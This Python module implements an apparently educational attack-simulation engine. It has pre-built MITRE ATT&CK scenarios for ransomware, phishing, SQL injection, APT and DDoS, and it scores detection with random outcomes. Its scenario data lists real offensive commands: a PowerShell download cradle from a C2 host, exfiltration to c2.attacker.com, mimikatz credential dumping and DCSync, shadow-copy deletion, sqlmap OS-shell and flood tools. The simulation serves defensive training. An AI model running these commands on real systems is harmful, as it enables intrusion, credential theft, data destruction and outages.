"""
Attack Scenario Engine
Executes attack simulations with MITRE ATT&CK mapping
"""
import asyncio
import uuid
import json
from datetime import datetime, timedelta
from typing import Optional, Dict, List, Any
from enum import Enum
from dataclasses import dataclass, field, asdict
import random


class AttackType(str, Enum):
    RANSOMWARE = "ransomware"
    PHISHING = "phishing"
    NETWORK_INTRUSION = "network_intrusion"
    WEB_APPLICATION = "web_application"
    PRIVILEGE_ESCALATION = "privilege_escalation"
    DATA_EXFILTRATION = "data_exfiltration"
    DDOS = "ddos"
    LATERAL_MOVEMENT = "lateral_movement"
    SUPPLY_CHAIN = "supply_chain"
    APT = "apt"


class AttackPhase(str, Enum):
    RECONNAISSANCE = "reconnaissance"
    WEAPONIZATION = "weaponization"
    DELIVERY = "delivery"
    EXPLOITATION = "exploitation"
    INSTALLATION = "installation"
    COMMAND_CONTROL = "command_control"
    ACTIONS_ON_OBJECTIVES = "actions_on_objectives"


class SimulationStatus(str, Enum):
    DRAFT = "draft"
    READY = "ready"
    RUNNING = "running"
    PAUSED = "paused"
    COMPLETED = "completed"
    FAILED = "failed"


@dataclass
class AttackStep:
    """Represents a single step in an attack chain"""
    id: str
    name: str
    description: str
    phase: AttackPhase
    mitre_technique: str
    mitre_tactic: str
    commands: List[str]
    expected_output: str
    detection_indicators: List[str]
    duration_seconds: int
    status: str = "pending"  # pending, running, completed, detected, blocked
    executed_at: Optional[datetime] = None
    result: Optional[str] = None

    def to_dict(self) -> Dict[str, Any]:
        data = asdict(self)
        data['phase'] = self.phase.value
        data['executed_at'] = self.executed_at.isoformat() if self.executed_at else None
        return data


@dataclass
class AttackScenario:
    """Represents a complete attack scenario"""
    id: str
    name: str
    description: str
    attack_type: AttackType
    difficulty: str  # beginner, intermediate, advanced, expert
    estimated_duration_minutes: int
    steps: List[AttackStep]
    target_environment: Dict[str, Any]
    objectives: List[str]
    mitre_techniques: List[str]
    tags: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        data = {
            'id': self.id,
            'name': self.name,
            'description': self.description,
            'attack_type': self.attack_type.value,
            'difficulty': self.difficulty,
            'estimated_duration_minutes': self.estimated_duration_minutes,
            'steps': [s.to_dict() for s in self.steps],
            'target_environment': self.target_environment,
            'objectives': self.objectives,
            'mitre_techniques': self.mitre_techniques,
            'tags': self.tags
        }
        return data


@dataclass
class SimulationResult:
    """Represents the result of a simulation run"""
    id: str
    scenario_id: str
    user_id: str
    status: SimulationStatus
    started_at: datetime
    completed_at: Optional[datetime] = None
    current_step: int = 0
    total_steps: int = 0
    steps_completed: int = 0
    steps_detected: int = 0
    steps_blocked: int = 0
    detection_rate: float = 0.0
    mean_time_to_detect: float = 0.0
    attack_log: List[Dict[str, Any]] = field(default_factory=list)
    defense_log: List[Dict[str, Any]] = field(default_factory=list)
    score: int = 0
    max_score: int = 100
    recommendations: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        data = {
            'id': self.id,
            'scenario_id': self.scenario_id,
            'user_id': self.user_id,
            'status': self.status.value,
            'started_at': self.started_at.isoformat(),
            'completed_at': self.completed_at.isoformat() if self.completed_at else None,
            'current_step': self.current_step,
            'total_steps': self.total_steps,
            'steps_completed': self.steps_completed,
            'steps_detected': self.steps_detected,
            'steps_blocked': self.steps_blocked,
            'detection_rate': self.detection_rate,
            'mean_time_to_detect': self.mean_time_to_detect,
            'attack_log': self.attack_log,
            'defense_log': self.defense_log,
            'score': self.score,
            'max_score': self.max_score,
            'recommendations': self.recommendations
        }
        return data


class ScenarioEngine:
    """Attack scenario execution engine"""

    # Pre-built attack scenarios
    SCENARIOS = {
        "ransomware_attack": AttackScenario(
            id="scenario_ransomware",
            name="Ransomware Attack Simulation",
            description="Simulates a full ransomware attack chain from initial access to encryption",
            attack_type=AttackType.RANSOMWARE,
            difficulty="intermediate",
            estimated_duration_minutes=60,
            target_environment={
                "network": "corporate_lan",
                "hosts": ["workstation-01", "file-server-01"],
                "services": ["smb", "rdp", "http"]
            },
            objectives=[
                "Gain initial access via phishing",
                "Establish persistence",
                "Perform lateral movement",
                "Encrypt files and demand ransom"
            ],
            mitre_techniques=["T1566", "T1059", "T1078", "T1486", "T1490"],
            steps=[
                AttackStep(
                    id="step1",
                    name="Phishing Email Delivery",
                    description="Send phishing email with malicious attachment",
                    phase=AttackPhase.DELIVERY,
                    mitre_technique="T1566.001",
                    mitre_tactic="Initial Access",
                    commands=["sendmail -t victim@target.com -a malware.docx"],
                    expected_output="Email delivered successfully",
                    detection_indicators=["Suspicious email attachment", "Macro execution"],
                    duration_seconds=30
                ),
                AttackStep(
                    id="step2",
                    name="Macro Execution",
                    description="Execute malicious macro to download payload",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1059.005",
                    mitre_tactic="Execution",
                    commands=["powershell -enc <base64_payload>"],
                    expected_output="Payload downloaded and executed",
                    detection_indicators=["PowerShell execution", "Network connection to C2"],
                    duration_seconds=15
                ),
                AttackStep(
                    id="step3",
                    name="Establish Persistence",
                    description="Create scheduled task for persistence",
                    phase=AttackPhase.INSTALLATION,
                    mitre_technique="T1053.005",
                    mitre_tactic="Persistence",
                    commands=["schtasks /create /tn 'Update' /tr 'malware.exe'"],
                    expected_output="Scheduled task created",
                    detection_indicators=["New scheduled task", "Registry modification"],
                    duration_seconds=10
                ),
                AttackStep(
                    id="step4",
                    name="Credential Harvesting",
                    description="Extract credentials from memory",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1003.001",
                    mitre_tactic="Credential Access",
                    commands=["mimikatz sekurlsa::logonpasswords"],
                    expected_output="Credentials extracted",
                    detection_indicators=["LSASS access", "Credential dumping tool"],
                    duration_seconds=20
                ),
                AttackStep(
                    id="step5",
                    name="Lateral Movement",
                    description="Move to file server using stolen credentials",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1021.002",
                    mitre_tactic="Lateral Movement",
                    commands=["psexec \\\\file-server-01 -u admin cmd.exe"],
                    expected_output="Connected to file server",
                    detection_indicators=["PsExec execution", "Remote service creation"],
                    duration_seconds=25
                ),
                AttackStep(
                    id="step6",
                    name="Disable Recovery",
                    description="Delete shadow copies and disable recovery",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1490",
                    mitre_tactic="Impact",
                    commands=["vssadmin delete shadows /all /quiet"],
                    expected_output="Shadow copies deleted",
                    detection_indicators=["VSS deletion", "bcdedit modification"],
                    duration_seconds=15
                ),
                AttackStep(
                    id="step7",
                    name="File Encryption",
                    description="Encrypt files and drop ransom note",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1486",
                    mitre_tactic="Impact",
                    commands=["ransomware.exe --encrypt --extensions doc,xls,pdf"],
                    expected_output="Files encrypted, ransom note dropped",
                    detection_indicators=["Mass file modification", "Ransom note creation"],
                    duration_seconds=60
                )
            ],
            tags=["ransomware", "malware", "encryption", "persistence"]
        ),
        "phishing_campaign": AttackScenario(
            id="scenario_phishing",
            name="Phishing Campaign",
            description="Simulates a targeted phishing campaign with credential harvesting",
            attack_type=AttackType.PHISHING,
            difficulty="beginner",
            estimated_duration_minutes=30,
            target_environment={
                "network": "corporate_lan",
                "hosts": ["mail-server", "web-server"],
                "services": ["smtp", "http", "https"]
            },
            objectives=[
                "Create convincing phishing page",
                "Send phishing emails",
                "Harvest credentials",
                "Test user awareness"
            ],
            mitre_techniques=["T1566", "T1598", "T1078"],
            steps=[
                AttackStep(
                    id="step1",
                    name="Setup Phishing Infrastructure",
                    description="Deploy phishing page on attacker server",
                    phase=AttackPhase.WEAPONIZATION,
                    mitre_technique="T1583.001",
                    mitre_tactic="Resource Development",
                    commands=["deploy_phishing_page.sh --template office365"],
                    expected_output="Phishing page deployed at attacker.com/login",
                    detection_indicators=["Suspicious domain registration"],
                    duration_seconds=60
                ),
                AttackStep(
                    id="step2",
                    name="Craft Phishing Email",
                    description="Create convincing phishing email",
                    phase=AttackPhase.WEAPONIZATION,
                    mitre_technique="T1566.002",
                    mitre_tactic="Initial Access",
                    commands=["create_email --template password_reset --target users.csv"],
                    expected_output="Phishing email template created",
                    detection_indicators=["Email spoofing", "Suspicious links"],
                    duration_seconds=30
                ),
                AttackStep(
                    id="step3",
                    name="Send Phishing Emails",
                    description="Send phishing emails to target list",
                    phase=AttackPhase.DELIVERY,
                    mitre_technique="T1566.002",
                    mitre_tactic="Initial Access",
                    commands=["sendmail --campaign phishing --list users.csv"],
                    expected_output="Emails sent to 100 targets",
                    detection_indicators=["Bulk email sending", "SPF/DKIM failures"],
                    duration_seconds=45
                ),
                AttackStep(
                    id="step4",
                    name="Credential Harvesting",
                    description="Collect submitted credentials",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1556",
                    mitre_tactic="Credential Access",
                    commands=["harvest_creds --server attacker.com"],
                    expected_output="15 credentials harvested",
                    detection_indicators=["Credential submission to external site"],
                    duration_seconds=120
                )
            ],
            tags=["phishing", "social_engineering", "credential_theft"]
        ),
        "sql_injection": AttackScenario(
            id="scenario_sqli",
            name="SQL Injection Attack",
            description="Exploits SQL injection vulnerability to extract database contents",
            attack_type=AttackType.WEB_APPLICATION,
            difficulty="beginner",
            estimated_duration_minutes=30,
            target_environment={
                "network": "dmz",
                "hosts": ["web-app-01"],
                "services": ["http", "mysql"]
            },
            objectives=[
                "Identify SQL injection points",
                "Extract database schema",
                "Dump sensitive data",
                "Escalate to OS access"
            ],
            mitre_techniques=["T1190", "T1059.004"],
            steps=[
                AttackStep(
                    id="step1",
                    name="Vulnerability Discovery",
                    description="Identify SQL injection points",
                    phase=AttackPhase.RECONNAISSANCE,
                    mitre_technique="T1595.002",
                    mitre_tactic="Reconnaissance",
                    commands=["sqlmap -u 'http://target/page?id=1' --batch"],
                    expected_output="SQL injection found in 'id' parameter",
                    detection_indicators=["SQL error messages", "Unusual query patterns"],
                    duration_seconds=60
                ),
                AttackStep(
                    id="step2",
                    name="Database Enumeration",
                    description="Extract database schema and tables",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1190",
                    mitre_tactic="Initial Access",
                    commands=["sqlmap -u 'http://target/page?id=1' --tables"],
                    expected_output="Found tables: users, orders, payments",
                    detection_indicators=["INFORMATION_SCHEMA queries", "UNION-based injection"],
                    duration_seconds=45
                ),
                AttackStep(
                    id="step3",
                    name="Data Extraction",
                    description="Dump user credentials from database",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1190",
                    mitre_tactic="Initial Access",
                    commands=["sqlmap -u 'http://target/page?id=1' -T users --dump"],
                    expected_output="Extracted 500 user records with password hashes",
                    detection_indicators=["Large data extraction", "Repeated query patterns"],
                    duration_seconds=90
                ),
                AttackStep(
                    id="step4",
                    name="OS Command Execution",
                    description="Attempt to execute OS commands via SQL",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1059.004",
                    mitre_tactic="Execution",
                    commands=["sqlmap -u 'http://target/page?id=1' --os-shell"],
                    expected_output="OS shell obtained on web server",
                    detection_indicators=["xp_cmdshell usage", "File write attempts"],
                    duration_seconds=60
                )
            ],
            tags=["sqli", "web_attack", "database", "owasp_top10"]
        ),
        "apt_simulation": AttackScenario(
            id="scenario_apt",
            name="Advanced Persistent Threat (APT) Simulation",
            description="Simulates a sophisticated APT attack with multiple stages",
            attack_type=AttackType.APT,
            difficulty="expert",
            estimated_duration_minutes=180,
            target_environment={
                "network": "enterprise",
                "hosts": ["dc-01", "exchange-01", "file-server-01", "workstation-*"],
                "services": ["ldap", "kerberos", "smb", "http", "smtp"]
            },
            objectives=[
                "Establish initial foothold",
                "Escalate to domain admin",
                "Maintain persistent access",
                "Exfiltrate sensitive data"
            ],
            mitre_techniques=["T1566", "T1059", "T1078", "T1003", "T1558", "T1048"],
            steps=[
                AttackStep(
                    id="step1",
                    name="Spear Phishing",
                    description="Send targeted spear phishing email to executive",
                    phase=AttackPhase.DELIVERY,
                    mitre_technique="T1566.001",
                    mitre_tactic="Initial Access",
                    commands=["send_spear_phish --target ceo@company.com"],
                    expected_output="Phishing email delivered",
                    detection_indicators=["Targeted phishing", "Executive targeting"],
                    duration_seconds=30
                ),
                AttackStep(
                    id="step2",
                    name="Initial Compromise",
                    description="Execute payload on victim workstation",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1059.001",
                    mitre_tactic="Execution",
                    commands=["powershell IEX(New-Object Net.WebClient).DownloadString('http://c2/payload')"],
                    expected_output="Beacon established",
                    detection_indicators=["PowerShell download cradle", "C2 communication"],
                    duration_seconds=20
                ),
                AttackStep(
                    id="step3",
                    name="Internal Reconnaissance",
                    description="Map internal network and identify high-value targets",
                    phase=AttackPhase.RECONNAISSANCE,
                    mitre_technique="T1087.002",
                    mitre_tactic="Discovery",
                    commands=["Get-ADComputer -Filter *", "Get-ADUser -Filter *"],
                    expected_output="Domain structure mapped",
                    detection_indicators=["LDAP enumeration", "AD queries"],
                    duration_seconds=60
                ),
                AttackStep(
                    id="step4",
                    name="Kerberoasting",
                    description="Request service tickets for offline cracking",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1558.003",
                    mitre_tactic="Credential Access",
                    commands=["Invoke-Kerberoast -OutputFormat hashcat"],
                    expected_output="Extracted 15 service ticket hashes",
                    detection_indicators=["TGS requests for SPNs", "Encryption downgrade"],
                    duration_seconds=45
                ),
                AttackStep(
                    id="step5",
                    name="Domain Admin Escalation",
                    description="Use cracked credentials for domain admin access",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1078.002",
                    mitre_tactic="Privilege Escalation",
                    commands=["runas /user:DOMAIN\\admin cmd.exe"],
                    expected_output="Domain admin access achieved",
                    detection_indicators=["Unusual admin login", "Privilege escalation"],
                    duration_seconds=30
                ),
                AttackStep(
                    id="step6",
                    name="DCSync Attack",
                    description="Replicate domain credentials from DC",
                    phase=AttackPhase.EXPLOITATION,
                    mitre_technique="T1003.006",
                    mitre_tactic="Credential Access",
                    commands=["mimikatz lsadump::dcsync /domain:company.com /all"],
                    expected_output="All domain hashes extracted",
                    detection_indicators=["Replication traffic", "DRSUAPI calls"],
                    duration_seconds=120
                ),
                AttackStep(
                    id="step7",
                    name="Data Exfiltration",
                    description="Exfiltrate sensitive files via encrypted channel",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1048.002",
                    mitre_tactic="Exfiltration",
                    commands=["exfil.exe --source \\\\file-server\\sensitive --dest c2.attacker.com"],
                    expected_output="500MB of data exfiltrated",
                    detection_indicators=["Large outbound transfer", "Encrypted tunnel"],
                    duration_seconds=300
                )
            ],
            tags=["apt", "advanced", "domain_compromise", "data_theft"]
        ),
        "ddos_simulation": AttackScenario(
            id="scenario_ddos",
            name="DDoS Attack Simulation",
            description="Simulates various DDoS attack vectors",
            attack_type=AttackType.DDOS,
            difficulty="intermediate",
            estimated_duration_minutes=45,
            target_environment={
                "network": "dmz",
                "hosts": ["web-server-01", "load-balancer"],
                "services": ["http", "https", "dns"]
            },
            objectives=[
                "Test DDoS mitigation",
                "Measure response time degradation",
                "Evaluate auto-scaling"
            ],
            mitre_techniques=["T1498", "T1499"],
            steps=[
                AttackStep(
                    id="step1",
                    name="SYN Flood Attack",
                    description="Launch SYN flood to exhaust connection table",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1498.001",
                    mitre_tactic="Impact",
                    commands=["hping3 -S --flood -V -p 80 target"],
                    expected_output="10,000 SYN packets/sec sent",
                    detection_indicators=["High SYN rate", "Connection table exhaustion"],
                    duration_seconds=120
                ),
                AttackStep(
                    id="step2",
                    name="HTTP Flood Attack",
                    description="Send massive HTTP requests to exhaust web server",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1499.002",
                    mitre_tactic="Impact",
                    commands=["slowloris target -p 80 -s 1000"],
                    expected_output="Server response time degraded 500%",
                    detection_indicators=["High request rate", "Slow response times"],
                    duration_seconds=180
                ),
                AttackStep(
                    id="step3",
                    name="DNS Amplification",
                    description="Use DNS amplification for volumetric attack",
                    phase=AttackPhase.ACTIONS_ON_OBJECTIVES,
                    mitre_technique="T1498.002",
                    mitre_tactic="Impact",
                    commands=["dns_amp.py --target victim_ip --resolvers dns_list.txt"],
                    expected_output="100x amplification achieved",
                    detection_indicators=["DNS traffic spike", "Spoofed source IPs"],
                    duration_seconds=120
                )
            ],
            tags=["ddos", "dos", "availability", "network_attack"]
        )
    }

    def __init__(self):
        self._simulations: Dict[str, SimulationResult] = {}
        self._active_simulations: Dict[str, asyncio.Task] = {}

    def get_available_scenarios(self) -> List[Dict[str, Any]]:
        """Get list of available attack scenarios"""
        return [
            {
                "id": scenario.id,
                "name": scenario.name,
                "description": scenario.description,
                "attack_type": scenario.attack_type.value,
                "difficulty": scenario.difficulty,
                "duration_minutes": scenario.estimated_duration_minutes,
                "steps_count": len(scenario.steps),
                "mitre_techniques": scenario.mitre_techniques,
                "tags": scenario.tags
            }
            for scenario in self.SCENARIOS.values()
        ]

    def get_scenario(self, scenario_id: str) -> Optional[AttackScenario]:
        """Get a specific scenario by ID"""
        for scenario in self.SCENARIOS.values():
            if scenario.id == scenario_id:
                return scenario
        return None

    async def start_simulation(
        self,
        scenario_id: str,
        user_id: str,
        options: Optional[Dict[str, Any]] = None
    ) -> SimulationResult:
        """Start a new attack simulation"""
        scenario = self.get_scenario(scenario_id)
        if not scenario:
            raise ValueError(f"Scenario not found: {scenario_id}")

        simulation_id = str(uuid.uuid4())

        result = SimulationResult(
            id=simulation_id,
            scenario_id=scenario_id,
            user_id=user_id,
            status=SimulationStatus.READY,
            started_at=datetime.utcnow(),
            total_steps=len(scenario.steps),
            max_score=len(scenario.steps) * 10
        )

        self._simulations[simulation_id] = result

        # Start simulation in background
        task = asyncio.create_task(self._run_simulation(result, scenario, options or {}))
        self._active_simulations[simulation_id] = task

        return result

    async def _run_simulation(
        self,
        result: SimulationResult,
        scenario: AttackScenario,
        options: Dict[str, Any]
    ):
        """Execute the simulation"""
        try:
            result.status = SimulationStatus.RUNNING

            for i, step in enumerate(scenario.steps):
                result.current_step = i + 1

                # Log attack step
                result.attack_log.append({
                    "timestamp": datetime.utcnow().isoformat(),
                    "step": step.name,
                    "phase": step.phase.value,
                    "technique": step.mitre_technique,
                    "status": "executing"
                })

                # Simulate step execution
                await asyncio.sleep(step.duration_seconds / 10)  # Speed up for demo

                # Simulate detection (random chance based on step)
                detection_chance = random.uniform(0.2, 0.5)
                was_detected = random.random() < detection_chance
                was_blocked = was_detected and random.random() < 0.3

                step.status = "blocked" if was_blocked else ("detected" if was_detected else "completed")
                step.executed_at = datetime.utcnow()

                if was_detected:
                    result.steps_detected += 1
                    result.defense_log.append({
                        "timestamp": datetime.utcnow().isoformat(),
                        "event": "Attack Detected",
                        "step": step.name,
                        "indicators": step.detection_indicators,
                        "action": "blocked" if was_blocked else "alerted"
                    })

                if was_blocked:
                    result.steps_blocked += 1
                else:
                    result.steps_completed += 1
                    result.score += 10

                # Update attack log with result
                result.attack_log[-1]["status"] = step.status
                result.attack_log[-1]["detected"] = was_detected

            # Calculate final metrics
            result.status = SimulationStatus.COMPLETED
            result.completed_at = datetime.utcnow()
            result.detection_rate = (result.steps_detected / result.total_steps) * 100

            # Generate recommendations
            result.recommendations = self._generate_recommendations(result, scenario)

        except asyncio.CancelledError:
            result.status = SimulationStatus.FAILED
        except Exception as e:
            result.status = SimulationStatus.FAILED
        finally:
            if result.id in self._active_simulations:
                del self._active_simulations[result.id]

    def _generate_recommendations(
        self,
        result: SimulationResult,
        scenario: AttackScenario
    ) -> List[str]:
        """Generate security recommendations based on simulation results"""
        recommendations = []

        if result.detection_rate < 50:
            recommendations.append(
                "Low detection rate - Consider implementing additional monitoring and detection rules"
            )

        if result.steps_blocked < result.total_steps * 0.3:
            recommendations.append(
                "Low blocking rate - Review and enhance automated response capabilities"
            )

        # Add attack-type specific recommendations
        if scenario.attack_type == AttackType.RANSOMWARE:
            recommendations.extend([
                "Implement application whitelisting to prevent unauthorized executables",
                "Enable and monitor shadow copy operations",
                "Deploy endpoint detection and response (EDR) solution"
            ])
        elif scenario.attack_type == AttackType.PHISHING:
            recommendations.extend([
                "Implement DMARC, SPF, and DKIM for email authentication",
                "Deploy email security gateway with URL rewriting",
                "Conduct regular security awareness training"
            ])
        elif scenario.attack_type == AttackType.APT:
            recommendations.extend([
                "Implement network segmentation to limit lateral movement",
                "Deploy privileged access management (PAM) solution",
                "Enable advanced audit policies for AD monitoring"
            ])

        return recommendations[:5]  # Return top 5 recommendations

    async def get_simulation(self, simulation_id: str) -> Optional[SimulationResult]:
        """Get simulation result by ID"""
        return self._simulations.get(simulation_id)

    async def get_user_simulations(self, user_id: str) -> List[SimulationResult]:
        """Get all simulations for a user"""
        return [s for s in self._simulations.values() if s.user_id == user_id]

    async def stop_simulation(self, simulation_id: str) -> bool:
        """Stop a running simulation"""
        if simulation_id in self._active_simulations:
            self._active_simulations[simulation_id].cancel()
            return True
        return False

    async def pause_simulation(self, simulation_id: str) -> bool:
        """Pause a running simulation"""
        result = self._simulations.get(simulation_id)
        if result and result.status == SimulationStatus.RUNNING:
            result.status = SimulationStatus.PAUSED
            return True
        return False

    async def resume_simulation(self, simulation_id: str) -> bool:
        """Resume a paused simulation"""
        result = self._simulations.get(simulation_id)
        if result and result.status == SimulationStatus.PAUSED:
            result.status = SimulationStatus.RUNNING
            return True
        return False


# Global instance
scenario_engine = ScenarioEngine()
